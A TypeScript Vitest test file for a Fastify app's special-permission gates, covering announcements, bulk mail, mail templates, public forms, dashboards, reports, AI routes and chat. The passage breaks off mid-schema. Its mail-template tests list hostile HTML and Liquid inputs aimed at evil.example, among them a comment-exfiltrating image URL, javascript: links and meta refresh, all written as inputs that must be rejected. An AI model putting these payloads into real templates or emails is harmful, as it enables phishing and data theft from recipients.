import Fastify, { type FastifyInstance, type FastifyRequest } from 'fastify'
import type { Knex } from 'knex'
import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest'

// Special permissions group 5 (Task 17), route by route. For each key: a person without it gets
// exactly what they got before (admin-only routes: the same 403; routes open to everyone until
// now: refused only once their role or they are left out), a holder gets the one named ability
// and nothing else from that route group, and an administrator is unchanged. Real gates
// (adminOrPermissionRefusal), an in-memory SQLite database.

const ADMIN = 'aaaaaaaa-0000-4000-8000-00000000000a'
const HOLDER = 'bbbbbbbb-0000-4000-8000-00000000000b'
const OTHER = 'cccccccc-0000-4000-8000-00000000000c'

const h = vi.hoisted(() => ({
  who: null as null | { id: string; role: string; email?: string; api_key_scopes?: unknown },
  admin: false,
  holds: new Set<string>(),
  knex: null as unknown,
  notified: [] as Array<{ to: string; subject: string }>,
  mailed: [] as Array<{ to: string; html: string }>
}))

vi.mock('../../../db/index.js', async (orig) => {
  const real = await orig<typeof import('../../../db/index.js')>()
  const knex = (await import('knex')).default
  const { sqliteAfterCreate, sqliteCompat } = await import('../../../db/sqlite.js')
  sqliteCompat()
  h.knex = knex({
    client: 'better-sqlite3',
    connection: { filename: ':memory:' },
    useNullAsDefault: true,
    pool: { min: 1, max: 1, afterCreate: sqliteAfterCreate }
  })
  return { ...real, db: h.knex }
})
vi.mock('../../../services/activity.js', async (orig) => ({
  ...(await orig<object>()),
  logActivity: vi.fn(async () => 1)
}))
vi.mock('../../../services/special-permissions.js', async (orig) => ({
  ...(await orig<object>()),
  hasPermission: vi.fn(async (user: { id?: string } | null, key: string) =>
    Boolean(user?.id && (user.id === ADMIN || h.holds.has(`${user.id}:${key}`)))
  )
}))
vi.mock('../../../services/permissions.js', async (orig) => ({
  ...(await orig<object>()),
  // Everyone may create, read and update `things` only.
  can: vi.fn(
    async (user: { id?: string } | null, action: string, collection: string) =>
      Boolean(user?.id) && collection === 'things' && ['create', 'update', 'read'].includes(action)
  )
}))
vi.mock('../../../services/notification-channels.js', async (orig) => ({
  ...(await orig<object>()),
  notifyUser: vi.fn(async (_app: unknown, to: string, n: { subject: string }) => {
    h.notified.push({ to, subject: n.subject })
  })
}))
vi.mock('../../../services/mail.js', async (orig) => ({
  ...(await orig<object>()),
  sendRawMail: vi.fn(async (m: { to: string; html: string }) => {
    h.mailed.push({ to: m.to, html: m.html })
  })
}))
vi.mock('../../../services/audience-gate.js', () => ({
  checkAudienceConfirm: vi.fn(async () => ({ blocked: false, confirmed: null })),
  logAudienceConfirm: vi.fn(async () => undefined)
}))
vi.mock('../../../services/collections.js', async (orig) => ({
  ...(await orig<object>()),
  getFields: vi.fn(async () => [{ field: 'name', type: 'string', special: [] }]),
  getRelations: vi.fn(async () => [])
}))
vi.mock('../../../routes/queues.js', async (orig) => ({
  ...(await orig<object>()),
  // Every queue is readable except Q-SECRET.
  canReadQueue: (q: { id?: unknown }) => String(q.id) !== 'Q-SECRET'
}))
vi.mock('../../../services/windowed-limit.js', () => ({
  overWindowLimit: vi.fn(async () => false)
}))
vi.mock('../../../services/items.js', async (orig) => ({
  ...(await orig<object>()),
  createOne: vi.fn(async () => ({ id: 1 }))
}))
vi.mock('../../../services/ai-client.js', async (orig) => ({
  ...(await orig<object>()),
  getAiClient: vi.fn(async () => ({ messages: {} })),
  getAiModelSettings: vi.fn(async () => ({ chatModel: 'm', answerCacheMinutes: 0 }))
}))
vi.mock('../../../hooks/ai-validation.js', async (orig) => ({
  ...(await orig<object>()),
  getAiCollectionSettings: vi.fn(async () => ({ document_autofill: true }))
}))
vi.mock('../../../middleware/authenticate.js', async (orig) => {
  const real = await orig<typeof import('../../../middleware/authenticate.js')>()
  const httpError = (statusCode: number, message: string, code: string) =>
    Object.assign(new Error(message), { statusCode, code })
  const authenticate = async (req: FastifyRequest) => {
    if (!h.who) throw httpError(401, 'Unauthorized', 'UNAUTHENTICATED')
    req.user = { ...h.who } as never
    req.isAdmin = h.admin
    req.authMethod = 'session' as never
  }
  return {
    ...real,
    authenticate,
    requireAuth: authenticate,
    requireAdmin: async (req: FastifyRequest) => {
      await authenticate(req)
      const r = real.adminRefusal(req)
      if (r) throw httpError(403, r.error, r.code)
    },
    requireAdminOrPermission: (key: string) => async (req: FastifyRequest) => {
      await authenticate(req)
      const r = await real.adminOrPermissionRefusal(req, key)
      if (r) throw httpError(403, r.error, r.code)
    }
  }
})

await import('../../../db/index.js')
const db = () => h.knex as Knex

function as(who: 'admin' | 'holder' | 'other', opts: { scopedKey?: boolean } = {}) {
  const id = who === 'admin' ? ADMIN : who === 'holder' ? HOLDER : OTHER
  h.who = {
    id,
    role: who === 'admin' ? 'admin-role' : 'staff-role',
    email: `${who}@example.test`,
    ...(opts.scopedKey ? { api_key_scopes: [{ collection: 'things', actions: ['read'] }] } : {})
  }
  h.admin = who === 'admin'
}
const hold = (key: string, id = HOLDER) => h.holds.add(`${id}:${key}`)

async function appWith(
  plugin: (a: FastifyInstance) => Promise<void>,
  prefix: string
): Promise<FastifyInstance> {
  const app = Fastify()
  app.decorate('redis', null as never)
  await app.register(plugin, { prefix })
  await app.ready()
  return app
}

beforeAll(async () => {
  await db().schema.createTable('nivaro_users', (t) => {
    t.uuid('id').primary()
    t.string('email')
    t.string('first_name')
    t.string('last_name')
    t.string('role')
    t.string('status')
    t.boolean('is_redacted').defaultTo(false)
  })
  await db()('nivaro_users').insert(
    [ADMIN, HOLDER, OTHER].map((id, i) => ({
      id,
      email: `${['admin', 'holder', 'other'][i]}@example.test`,
      first_name: ['Ada', 'Hal', 'Oli'][i],
      role: i === 0 ? 'admin-role' : 'staff-role',
      status: 'active'
    }))
  )
})

beforeEach(() => {
  h.holds.clear()
  h.notified.length = 0
  h.mailed.length = 0
  as('other')
})

afterAll(async () => {
  await db().destroy()
})

// ─── core.announcements.post ─────────────────────────────────────────────────

describe('core.announcements.post', () => {
  const KEY = 'core.announcements.post'
  let app: FastifyInstance
  const send = () =>
    app.inject({
      method: 'POST',
      url: '/announcements',
      payload: {
        message: 'Hello',
        channels: ['banner'],
        audience: { user_ids: [OTHER] },
        scheduled_send_at: new Date(Date.now() + 86_400_000).toISOString()
      }
    })

  beforeAll(async () => {
    await db().schema.createTable('nivaro_announcements', (t) => {
      t.increments('id')
      t.string('subject')
      t.text('message')
      t.string('severity')
      t.text('roles')
      t.text('channels')
      t.text('audience')
      t.datetime('starts_at')
      t.datetime('ends_at')
      t.boolean('require_ack')
      t.boolean('is_active')
      t.datetime('scheduled_send_at')
      t.datetime('sent_at')
      t.uuid('created_by')
      t.datetime('created_at')
      t.datetime('updated_at')
    })
    await db().schema.createTable('nivaro_announcement_acks', (t) => {
      t.increments('id')
      t.integer('announcement')
      t.uuid('user')
    })
    const { announcementRoutes } = await import('../../../routes/announcements.js')
    app = await appWith(announcementRoutes, '/announcements')
  })
  afterAll(() => app.close())

  it('a non-holder is refused composing and the list exactly as before', async () => {
    expect((await send()).statusCode).toBe(403)
    const list = await app.inject({ method: 'GET', url: '/announcements' })
    expect(list.statusCode).toBe(403)
    expect(list.json()).toMatchObject({ code: 'ADMIN_ONLY' })
  })

  it("a holder posts, then sees and changes only their own; another sender's stays hidden", async () => {
    as('admin')
    expect((await send()).statusCode).toBe(201)
    hold(KEY)
    as('holder')
    const mine = await send()
    expect(mine.statusCode).toBe(201)
    const myId = (mine.json() as { data: { id: number } }).data.id
    const list = (await app.inject({ method: 'GET', url: '/announcements' })).json() as {
      data: Array<{ id: number; created_by: string }>
    }
    expect(list.data.map((r) => r.id)).toEqual([myId])
    const adminsId = Number(
      (
        (await db()('nivaro_announcements').where('created_by', ADMIN).first('id')) as {
          id: number
        }
      ).id
    )
    expect(
      (await app.inject({ method: 'PATCH', url: `/announcements/${adminsId}`, payload: {} }))
        .statusCode
    ).toBe(404)
    expect(
      (await app.inject({ method: 'DELETE', url: `/announcements/${adminsId}` })).statusCode
    ).toBe(404)
    expect(
      (
        await app.inject({
          method: 'PATCH',
          url: `/announcements/${myId}`,
          payload: { message: 'x' }
        })
      ).statusCode
    ).toBe(200)
    // Templates and test sends stay administrator-only.
    expect((await app.inject({ method: 'GET', url: '/announcements/templates' })).statusCode).toBe(
      403
    )
  })

  it('an API key limited to named collections stays out, holder or not', async () => {
    hold(KEY)
    as('holder', { scopedKey: true })
    expect((await send()).json()).toMatchObject({ code: 'API_KEY_SCOPE_MISSING' })
  })
})

// ─── core.notifications.broadcast ────────────────────────────────────────────

describe('core.notifications.broadcast', () => {
  const KEY = 'core.notifications.broadcast'
  let app: FastifyInstance
  const bulk = (html?: string) =>
    app.inject({
      method: 'POST',
      url: '/notifications/bulk',
      payload: {
        subject: 'Heads up',
        message: 'Plain <b>text</b>',
        ...(html ? { html } : {}),
        user_ids: [OTHER],
        channels: { inapp: true, email: true }
      }
    })

  beforeAll(async () => {
    const { notificationsRoutes } = await import('../../../routes/notifications.js')
    app = await appWith(notificationsRoutes, '/notifications')
  })
  afterAll(() => app.close())

  it('a non-holder is refused and nobody is told', async () => {
    const res = await bulk()
    expect(res.statusCode).toBe(403)
    expect(res.json()).toMatchObject({ code: 'ADMIN_ONLY' })
    expect(h.notified).toEqual([])
  })

  it('a holder sends plain text only; their hand-written HTML never reaches the email', async () => {
    hold(KEY)
    as('holder')
    const res = await bulk('<a href="https://evil.example">Click</a>')
    expect(res.statusCode).toBe(200)
    expect(h.notified).toEqual([{ to: OTHER, subject: 'Heads up' }])
    expect(h.mailed).toHaveLength(1)
    expect(h.mailed[0].html).not.toContain('evil.example')
    expect(h.mailed[0].html).toContain('&lt;b>')
  })

  it('an administrator still sends their HTML', async () => {
    as('admin')
    await bulk('<p>Admin <b>html</b></p>')
    expect(h.mailed[0].html).toBe('<p>Admin <b>html</b></p>')
  })
})

// ─── core.mail.edit_templates ────────────────────────────────────────────────

// core.mail.edit_templates is NOT registered in this release (unregistered = hasPermission false
// for every non-admin). Its holder checks stay in place, dormant; the holder tests below grant
// the key through the mock to keep them proven for when it comes back.
describe('core.mail.edit_templates (dormant)', () => {
  const KEY = 'core.mail.edit_templates'
  let app: FastifyInstance

  beforeAll(async () => {
    await db().schema.createTable('nivaro_mail_templates', (t) => {
      t.increments('id')
      t.string('name')
      t.text('body')
      t.uuid('updated_by')
      t.datetime('updated_at')
    })
    const { mailTemplateRoutes } = await import('../../../routes/mail-templates.js')
    app = await appWith(mailTemplateRoutes, '/mail-templates')
  })
  afterAll(() => app.close())

  it('a non-holder is refused exactly as before', async () => {
    const res = await app.inject({ method: 'GET', url: '/mail-templates/sample-data' })
    expect(res.statusCode).toBe(403)
    expect(res.json()).toMatchObject({ code: 'ADMIN_ONLY' })
  })

  it('this release: a non-admin cannot save a template; an administrator can', async () => {
    const { PERMISSIONS } = await import('../../../services/core-permissions/ai-comms-reports.js')
    expect(PERMISSIONS.some((d) => d.key === KEY)).toBe(false)
    const res = await app.inject({
      method: 'PUT',
      url: '/mail-templates/message',
      payload: { body: '<p>x</p>' }
    })
    expect(res.statusCode).toBe(403)
    expect(res.json()).toMatchObject({ code: 'ADMIN_ONLY' })
    as('admin')
    const ok = await app.inject({
      method: 'PUT',
      url: '/mail-templates/message',
      payload: { body: "{% layout 'base' %}{% block content %}<p>x</p>{% endblock %}" }
    })
    expect(ok.statusCode, ok.body).toBe(200)
    await db()('nivaro_mail_templates').where({ name: 'message' }).del()
  })

  it('(dormant) a holder template that cannot be rendered is refused, never let through', async () => {
    hold(KEY)
    as('holder')
    const res = await app.inject({
      method: 'PUT',
      url: '/mail-templates/message',
      payload: { body: "{% layout 'base' %}{% block content %}{% if x %}<p>x</p>{% endblock %}" }
    })
    expect(res.statusCode, res.body).toBe(400)
    expect(res.json()).toMatchObject({ code: 'EXTERNAL_URL_NOT_ALLOWED' })
  })

  it('a holder opens the editor but tests only to their own address', async () => {
    hold(KEY)
    as('holder')
    expect(
      (await app.inject({ method: 'GET', url: '/mail-templates/sample-data' })).statusCode
    ).toBe(200)
    const other = await app.inject({
      method: 'POST',
      url: '/mail-templates/message/test-send',
      payload: { to: 'someone@else.test', body: '<p>x</p>' }
    })
    expect(other.statusCode).toBe(403)
    expect(other.json()).toMatchObject({ code: 'TEST_TO_SELF_ONLY' })
    expect(h.mailed).toEqual([])
    const own = await app.inject({
      method: 'POST',
      url: '/mail-templates/message/test-send',
      payload: { body: '<p>x</p>' }
    })
    expect(own.statusCode).toBe(200)
    expect(h.mailed.map((m) => m.to)).toEqual(['holder@example.test'])
  })

  const save = (name: string, body: string) =>
    app.inject({ method: 'PUT', url: `/mail-templates/${name}`, payload: { body } })
  const WRAP = (inner: string) => `{% layout 'base' %}{% block content %}${inner}{% endblock %}`

  it('a holder never changes the email frame (base), saving or reverting', async () => {
    hold(KEY)
    as('holder')
    for (const res of [
      await save('base', '<p>x</p>'),
      await app.inject({ method: 'DELETE', url: '/mail-templates/base' })
    ]) {
      expect(res.statusCode).toBe(403)
      expect(res.json()).toMatchObject({ code: 'TEMPLATE_ADMIN_ONLY' })
    }
  })

  it('a holder cannot point a template at another site, however it is written', async () => {
    hold(KEY)
    as('holder')
    for (const inner of [
      '<img src="https://evil.example/p.png">',
      '<a href="//evil.example/x">x</a>',
      `<img src="{{ 'https://evil.example/?d=' | append: latest_comment.text }}">`,
      '<a href="{% if x %}https://evil.example{% endif %}">x</a>',
      '<a href="{{ action_url }}?next=https://evil.example">x</a>',
      '<a href="{{ action_url | append: subject }}">x</a>',
      '<img srcset="/a.png 1x, https://evil.example/b.png 2x">',
      '<div style="background:url(https://evil.example/b.png)"></div>',
      '<meta http-equiv="refresh" content="0; url=https://evil.example">',
      '<form action="https://evil.example"></form>',
      '<a href="javascript:alert(1)">x</a>',
      "Visit {{ 'ht' | append: 'tps:' }}{{ '/' }}{{ '/' }}evil.example today"
    ]) {
      const res = await save('message', WRAP(inner))
      expect(res.statusCode, `${inner} → ${res.body}`).toBe(400)
      expect(res.json(), inner).toMatchObject({ code: 'EXTERNAL_URL_NOT_ALLOWED' })
    }
    expect(await db()('nivaro_mail_templates').where({ name: 'message' }).first()).toBeUndefined()
  })

  it('a holder saves a template that stays in the app; an administrator is not limited', async () => {
    hold(KEY)
    as('holder')
    const ok = await save(
      'message',
      WRAP('<p>{{ message }}</p><a href="{{ action_url }}">Open</a> <a href="/my-work">Mine</a>')
    )
    expect(ok.statusCode, ok.body).toBe(200)
    as('admin')
    const adm = await save('message', WRAP('<img src="https://cdn.example/logo.png">'))
    expect(adm.statusCode, adm.body).toBe(200)
  })
})

// ─── core.forms.create_public ────────────────────────────────────────────────

describe('core.forms.create_public', () => {
  const KEY = 'core.forms.create_public'
  let app: FastifyInstance
  const create = (collection = 'things') =>
    app.inject({
      method: 'POST',
      url: '/submission-forms',
      payload: { name: 'Feedback', collection, fields: ['name'] }
    })

  beforeAll(async () => {
    await db().schema.createTable('nivaro_submission_forms', (t) => {
      t.uuid('id').primary()
      t.string('name')
      t.string('collection')
      t.text('fields')
      t.text('form_config')
      t.string('token')
      t.string('password_hash')
      t.datetime('expires_at')
      t.integer('rate_limit_per_hour')
      t.boolean('is_active')
      t.text('success_message')
      t.integer('layout_id')
      t.uuid('created_by')
      t.boolean('created_via_permission').nullable()
      t.datetime('created_at')
      t.datetime('updated_at')
    })
    await db().schema.createTable('nivaro_submissions', (t) => {
      t.uuid('id').primary()
      t.uuid('form')
      t.text('data')
      t.string('ip')
      t.string('collection_id')
      t.datetime('created_at')
    })
    const { submissionFormsRoutes } = await import('../../../routes/submission-forms.js')
    app = await appWith(submissionFormsRoutes, '/submission-forms')
  })
  afterAll(() => app.close())

  it('a non-holder is refused exactly as before', async () => {
    const res = await create()
    expect(res.statusCode).toBe(403)
    expect(res.json()).toMatchObject({ code: 'ADMIN_ONLY' })
  })

  it('a holder makes forms only where they may create records, and manages only their own', async () => {
    as('admin')
    const adminForm = (await create('secrets')).json() as { data: { id: string } }
    hold(KEY)
    as('holder')
    expect((await create('secrets')).statusCode).toBe(403)
    const mine = await create('things')
    expect(mine.statusCode).toBe(201)
    const myId = (mine.json() as { data: { id: string } }).data.id
    const list = (await app.inject({ method: 'GET', url: '/submission-forms' })).json() as {
      data: Array<{ id: string }>
    }
    expect(list.data.map((f) => f.id)).toEqual([myId])
    for (const [method, url] of [
      ['GET', `/submission-forms/${adminForm.data.id}`],
      ['PATCH', `/submission-forms/${adminForm.data.id}`],
      ['DELETE', `/submission-forms/${adminForm.data.id}`],
      ['GET', `/submission-forms/${adminForm.data.id}/submissions`]
    ] as const) {
      const res = await app.inject({ method, url, ...(method === 'PATCH' ? { payload: {} } : {}) })
      expect(res.statusCode, `${method} ${url}`).toBe(404)
    }
    // Pointing their own form at a collection they cannot create in is refused too.
    const moved = await app.inject({
      method: 'PATCH',
      url: `/submission-forms/${myId}`,
      payload: { collection: 'secrets' }
    })
    expect(moved.statusCode).toBe(403)
  })

  it("a holder's public form stops taking submissions once they lose it", async () => {
    hold(KEY)
    as('holder')
    const mine = (await create('things')).json() as { data: { id: string } }
    const { token } = (await db()('nivaro_submission_forms')
      .where('id', mine.data.id)
      .first('token')) as { token: string }
    const submit = () =>
      app.inject({
        method: 'POST',
        url: `/submission-forms/public/${token}`,
        payload: { data: { name: 'x' } }
      })
    const ok = await submit()
    expect(ok.statusCode, ok.body).toBe(201)
    h.holds.clear()
    expect((await submit()).statusCode).toBe(410)
  })

  it('the marker is set when a holder makes a form, never when an administrator does', async () => {
    as('admin')
    const adminForm = (await create('things')).json() as { data: { id: string } }
    hold(KEY)
    as('holder')
    const mine = (await create('things')).json() as { data: { id: string } }
    const flag = async (id: string) =>
      (
        (await db()('nivaro_submission_forms').where({ id }).first('created_via_permission')) as {
          created_via_permission: unknown
        }
      ).created_via_permission
    expect(Boolean(await flag(mine.data.id))).toBe(true)
    expect(await flag(adminForm.data.id)).toBeNull()
  })

  it('an older form (no marker) keeps the old rule: an active creator without the key still publishes', async () => {
    const id = 'eeeeeeee-0000-4000-8000-000000000001'
    await db()('nivaro_submission_forms').insert({
      id,
      name: 'Old',
      collection: 'things',
      fields: JSON.stringify(['name']),
      token: 'old-form-token',
      is_active: true,
      rate_limit_per_hour: 60,
      created_by: OTHER, // e.g. an administrator since demoted; holds no key
      created_via_permission: null,
      created_at: new Date('2020-01-01')
    })
    const res = await app.inject({
      method: 'POST',
      url: '/submission-forms/public/old-form-token',
      payload: { data: { name: 'x' } }
    })
    expect(res.statusCode, res.body).toBe(201)
  })
})

// ─── core.notifications.manage_others ────────────────────────────────────────

describe('core.notifications.manage_others', () => {
  const KEY = 'core.notifications.manage_others'
  let app: FastifyInstance
  let othersSub = 0
  let secretSub = 0
  let queueSub = 0

  beforeAll(async () => {
    await db().schema.createTable('nivaro_notification_subscriptions', (t) => {
      t.increments('id')
      t.uuid('user')
      t.string('collection')
      t.string('queue_id')
      t.integer('queue_view_id')
      t.string('event_type')
      t.string('filter_field')
      t.string('filter_value')
      t.text('filters')
      t.string('label')
      t.boolean('is_active')
      t.string('digest_frequency')
      t.boolean('notify_inapp')
      t.boolean('notify_email')
      t.datetime('created_at')
    })
    const [row] = await db()('nivaro_notification_subscriptions')
      .insert({
        user: ADMIN,
        collection: 'things',
        event_type: 'create',
        is_active: true,
        digest_frequency: 'instant',
        created_at: new Date()
      })
      .returning('id')
    othersSub = Number(typeof row === 'object' ? (row as { id: number }).id : row)
    const idOf = (r: unknown) => Number(typeof r === 'object' ? (r as { id: number }).id : r)
    // A rule on a collection nobody but an administrator may read.
    const [s1] = await db()('nivaro_notification_subscriptions')
      .insert({
        user: ADMIN,
        collection: 'secrets',
        event_type: 'create',
        is_active: true,
        digest_frequency: 'instant',
        created_at: new Date()
      })
      .returning('id')
    secretSub = idOf(s1)
    // A queue rule on a readable collection whose queue the holder cannot read.
    await db().schema.createTable('nivaro_queues', (t) => {
      t.string('id').primary()
      t.string('name')
    })
    await db()('nivaro_queues').insert({ id: 'Q-SECRET', name: 'Secret queue' })
    const [s2] = await db()('nivaro_notification_subscriptions')
      .insert({
        user: ADMIN,
        collection: 'things',
        queue_id: 'Q-SECRET',
        event_type: 'create',
        is_active: true,
        digest_frequency: 'daily',
        created_at: new Date()
      })
      .returning('id')
    queueSub = idOf(s2)
    const { notificationSubscriptionsRoutes } = await import(
      '../../../routes/notification-subscriptions.js'
    )
    app = await appWith(notificationSubscriptionsRoutes, '/notification-subscriptions')
  })
  afterAll(() => app.close())

  it("a non-holder cannot see or change another person's rules", async () => {
    expect(
      (await app.inject({ method: 'GET', url: `/notification-subscriptions?user=${ADMIN}` }))
        .statusCode
    ).toBe(403)
    expect(
      (
        await app.inject({
          method: 'PATCH',
          url: `/notification-subscriptions/${othersSub}`,
          payload: { label: 'mine now' }
        })
      ).statusCode
    ).toBe(403)
    expect(
      (await app.inject({ method: 'GET', url: '/notification-subscriptions/admin/all' })).statusCode
    ).toBe(403)
  })

  it('a holder cannot touch, see or count a rule they could not read themselves', async () => {
    hold(KEY)
    as('holder')
    for (const id of [secretSub, queueSub]) {
      const patched = await app.inject({
        method: 'PATCH',
        url: `/notification-subscriptions/${id}`,
        payload: { label: 'x' }
      })
      expect(patched.statusCode, String(id)).toBe(404)
      const deleted = await app.inject({
        method: 'DELETE',
        url: `/notification-subscriptions/${id}`
      })
      expect(deleted.statusCode, String(id)).toBe(404)
    }
    type Stat = { collection: string; events: Record<string, number> }
    const stats = (
      await app.inject({ method: 'GET', url: '/notification-subscriptions/admin/stats' })
    ).json() as { data: Stat[] }
    // Only the plain `things` rule: the queue rule on `things` sits behind an unreadable queue.
    expect(stats.data).toEqual([{ collection: 'things', events: { create: 1 }, total: 1 }])
    as('admin')
    const all = (
      await app.inject({ method: 'GET', url: '/notification-subscriptions/admin/stats' })
    ).json() as { data: Stat[] }
    expect(all.data.find((r) => r.collection === 'things')?.events.create).toBe(2)
    expect(all.data.find((r) => r.collection === 'secrets')?.events.create).toBe(1)
  })

  it("a holder lists, changes and removes another person's rules", async () => {
    hold(KEY)
    as('holder')
    const list = await app.inject({
      method: 'GET',
      url: `/notification-subscriptions?user=${ADMIN}`
    })
    // The rule on a collection the holder cannot read is left out.
    expect(
      (list.json() as { data: Array<{ collection: string }> }).data.map((r) => r.collection)
    ).toEqual(['things'])
    const all = await app.inject({ method: 'GET', url: '/notification-subscriptions/admin/all' })
    expect(all.statusCode).toBe(200)
    expect(
      (all.json() as { data: Array<{ collection: string }> }).data.map((r) => r.collection)
    ).toEqual(['things'])
    const stats = await app.inject({
      method: 'GET',
      url: '/notification-subscriptions/admin/stats'
    })
    expect(JSON.stringify(stats.json())).not.toContain('secrets')
    expect(
      (
        await app.inject({
          method: 'PATCH',
          url: `/notification-subscriptions/${othersSub}`,
          payload: { label: 'tidied' }
        })
      ).statusCode
    ).toBe(200)
    expect(
      (await app.inject({ method: 'DELETE', url: `/notification-subscriptions/${othersSub}` }))
        .statusCode
    ).toBe(200)
  })
})

// ─── core.dashboards.create + core.dashboards.edit_shared ────────────────────

describe('core.dashboards.create and core.dashboards.edit_shared', () => {
  let app: FastifyInstance
  const SHARED = 'dddddddd-0000-4000-8000-000000000001'
  const PRIVATE = 'dddddddd-0000-4000-8000-000000000002'
  const ROLE_SHARED = 'dddddddd-0000-4000-8000-000000000003'

  beforeAll(async () => {
    await db().schema.createTable('nivaro_dashboards', (t) => {
      t.uuid('id').primary()
      t.string('name')
      t.uuid('user')
      t.boolean('is_shared')
      t.string('role_id')
      t.text('global_filters')
      t.datetime('created_at')
      t.datetime('updated_at')
    })
    await db().schema.createTable('nivaro_dashboard_widgets', (t) => {
      t.uuid('id').primary()
      t.uuid('dashboard')
      t.integer('row')
      t.integer('col')
    })
    await db()('nivaro_dashboards').insert([
      { id: SHARED, name: 'Team', user: ADMIN, is_shared: true, created_at: new Date() },
      { id: PRIVATE, name: 'Mine', user: ADMIN, is_shared: false, created_at: new Date() },
      {
        id: ROLE_SHARED,
        name: 'Staff',
        user: ADMIN,
        is_shared: true,
        role_id: 'STAFF-ROLE',
        created_at: new Date()
      }
    ])
    const { dashboardsRoutes } = await import('../../../routes/dashboards.js')
    app = await appWith(dashboardsRoutes, '/dashboards')
  })
  afterAll(() => app.close())

  it('creating a dashboard needs core.dashboards.create (every role holds it on day one)', async () => {
    const make = () => app.inject({ method: 'POST', url: '/dashboards', payload: { name: 'N' } })
    const refused = await make()
    expect(refused.statusCode).toBe(403)
    expect(refused.json()).toMatchObject({ code: 'PERMISSION_REQUIRED' })
    hold('core.dashboards.create', OTHER)
    expect((await make()).statusCode).toBe(201)
  })

  it("a non-holder still cannot edit someone else's shared dashboard", async () => {
    const res = await app.inject({
      method: 'PATCH',
      url: `/dashboards/${SHARED}`,
      payload: { name: 'Renamed' }
    })
    expect(res.statusCode).toBe(403)
  })

  it('a role-scoped shared dashboard matches the role whatever its case', async () => {
    hold('core.dashboards.edit_shared')
    as('holder') // role 'staff-role'; the dashboard says 'STAFF-ROLE'
    const res = await app.inject({
      method: 'PATCH',
      url: `/dashboards/${ROLE_SHARED}`,
      payload: { name: 'Staff board' }
    })
    expect(res.statusCode, res.body).toBe(200)
  })

  it('a holder edits a shared dashboard, never a private one, and never who it is shared with', async () => {
    hold('core.dashboards.edit_shared')
    as('holder')
    expect(
      (
        await app.inject({
          method: 'PATCH',
          url: `/dashboards/${SHARED}`,
          payload: { name: 'Renamed' }
        })
      ).statusCode
    ).toBe(200)
    expect(
      (
        await app.inject({
          method: 'PATCH',
          url: `/dashboards/${SHARED}`,
          payload: { is_shared: false }
        })
      ).statusCode
    ).toBe(403)
    expect(
      (await app.inject({ method: 'PATCH', url: `/dashboards/${PRIVATE}`, payload: { name: 'X' } }))
        .statusCode
    ).toBe(403)
    expect((await app.inject({ method: 'DELETE', url: `/dashboards/${SHARED}` })).statusCode).toBe(
      403
    )
  })
})

// ─── core.reports.build ──────────────────────────────────────────────────────

describe('core.reports.build', () => {
  let app: FastifyInstance

  beforeAll(async () => {
    await db().schema.createTable('nivaro_report_defs', (t) => {
      t.uuid('id').primary()
      t.string('name')
      t.string('icon')
      t.text('description')
      t.uuid('owner')
      t.boolean('is_shared')
      t.string('role_id')
      t.datetime('created_at')
      t.datetime('updated_at')
    })
    const { reportStudioRoutes } = await import('../../../routes/report-studio.js')
    app = await appWith(reportStudioRoutes, '/report-studio')
  })
  afterAll(() => app.close())

  it('creating a report needs it; holding it is enough (never admin)', async () => {
    const make = () => app.inject({ method: 'POST', url: '/report-studio', payload: { name: 'R' } })
    const refused = await make()
    expect(refused.statusCode).toBe(403)
    expect(refused.json()).toMatchObject({ code: 'PERMISSION_REQUIRED' })
    hold('core.reports.build', OTHER)
    expect((await make()).statusCode).toBe(200)
  })

  it('composing with AI and copying a widget are building too', async () => {
    for (const url of ['/report-studio/r1/ai-build', '/report-studio/r1/widgets/w1/copy']) {
      const res = await app.inject({ method: 'POST', url, payload: {} })
      expect(res.statusCode, url).toBe(403)
      expect(res.json(), url).toMatchObject({ code: 'PERMISSION_REQUIRED' })
    }
    hold('core.reports.build', OTHER)
    for (const url of ['/report-studio/r1/ai-build', '/report-studio/r1/widgets/w1/copy']) {
      const res = await app.inject({ method: 'POST', url, payload: {} })
      expect(res.statusCode, url).not.toBe(403)
    }
  })
})

// ─── core.ai.ask + core.ai.autofill ──────────────────────────────────────────

describe('core.ai.ask and core.ai.autofill', () => {
  let app: FastifyInstance

  beforeAll(async () => {
    const { aiRoutes } = await import('../../../routes/ai.js')
    const { aiFeatureRoutes } = await import('../../../routes/ai-features.js')
    app = await appWith(async (a) => {
      await a.register(aiRoutes)
      await a.register(aiFeatureRoutes)
    }, '/ai')
  })
  afterAll(() => app.close())

  it('background research is Ask AI too', async () => {
    const res = await app.inject({
      method: 'POST',
      url: '/ai/research',
      payload: { question: 'q' }
    })
    expect(res.statusCode).toBe(403)
    expect(res.json()).toMatchObject({ code: 'PERMISSION_REQUIRED' })
    hold('core.ai.ask', OTHER)
    const held = await app.inject({
      method: 'POST',
      url: '/ai/research',
      payload: { question: 'q' }
    })
    expect(held.statusCode).not.toBe(403)
  })

  it('Ask AI refuses someone left out before anything is asked', async () => {
    const res = await app.inject({
      method: 'POST',
      url: '/ai/chat',
      payload: { messages: [] }
    })
    expect(res.statusCode).toBe(403)
    expect(res.json()).toMatchObject({ code: 'PERMISSION_REQUIRED' })
  })

  it('a holder reaches Ask AI (here: its own input check answers)', async () => {
    hold('core.ai.ask', OTHER)
    const res = await app.inject({ method: 'POST', url: '/ai/chat', payload: { messages: [] } })
    expect(res.statusCode).toBe(400)
  })

  it('document autofill is offered only to a holder', async () => {
    const cfg = async () =>
      (
        (await app.inject({ method: 'GET', url: '/ai/extract-record/config/things' })).json() as {
          data: { enabled: boolean }
        }
      ).data.enabled
    expect(await cfg()).toBe(false)
    const start = await app.inject({ method: 'POST', url: '/ai/extract-record' })
    expect(start.statusCode).toBe(403)
    expect(start.json()).toMatchObject({ code: 'PERMISSION_REQUIRED' })
    hold('core.ai.autofill', OTHER)
    expect(await cfg()).toBe(true)
  })
})

// ─── core.chat.create_public_channel ─────────────────────────────────────────

describe('core.chat.create_public_channel', () => {
  const KEY = 'core.chat.create_public_channel'
  let app: FastifyInstance
  let n = 0
  const make = (visibility: string) =>
    app.inject({
      method: 'POST',
      url: '/chat/channels',
      payload: { name: `Room ${++n}`, visibility }
    })

  beforeAll(async () => {
    await db().schema.createTable('nivaro_chat_channels', (t) => {
      t.increments('id')
      t.string('key')
      t.string('name')
      t.string('topic')
      t.string('visibility')
      t.string('role')
      t.uuid('created_by')
      t.boolean('is_archived').defaultTo(false)
      t.boolean('is_direct').defaultTo(false)
      t.text('default_roles')
    })
    await db().schema.createTable('nivaro_chat_memberships', (t) => {
      t.increments('id')
      t.uuid('user')
      t.string('room')
      t.datetime('joined_at')
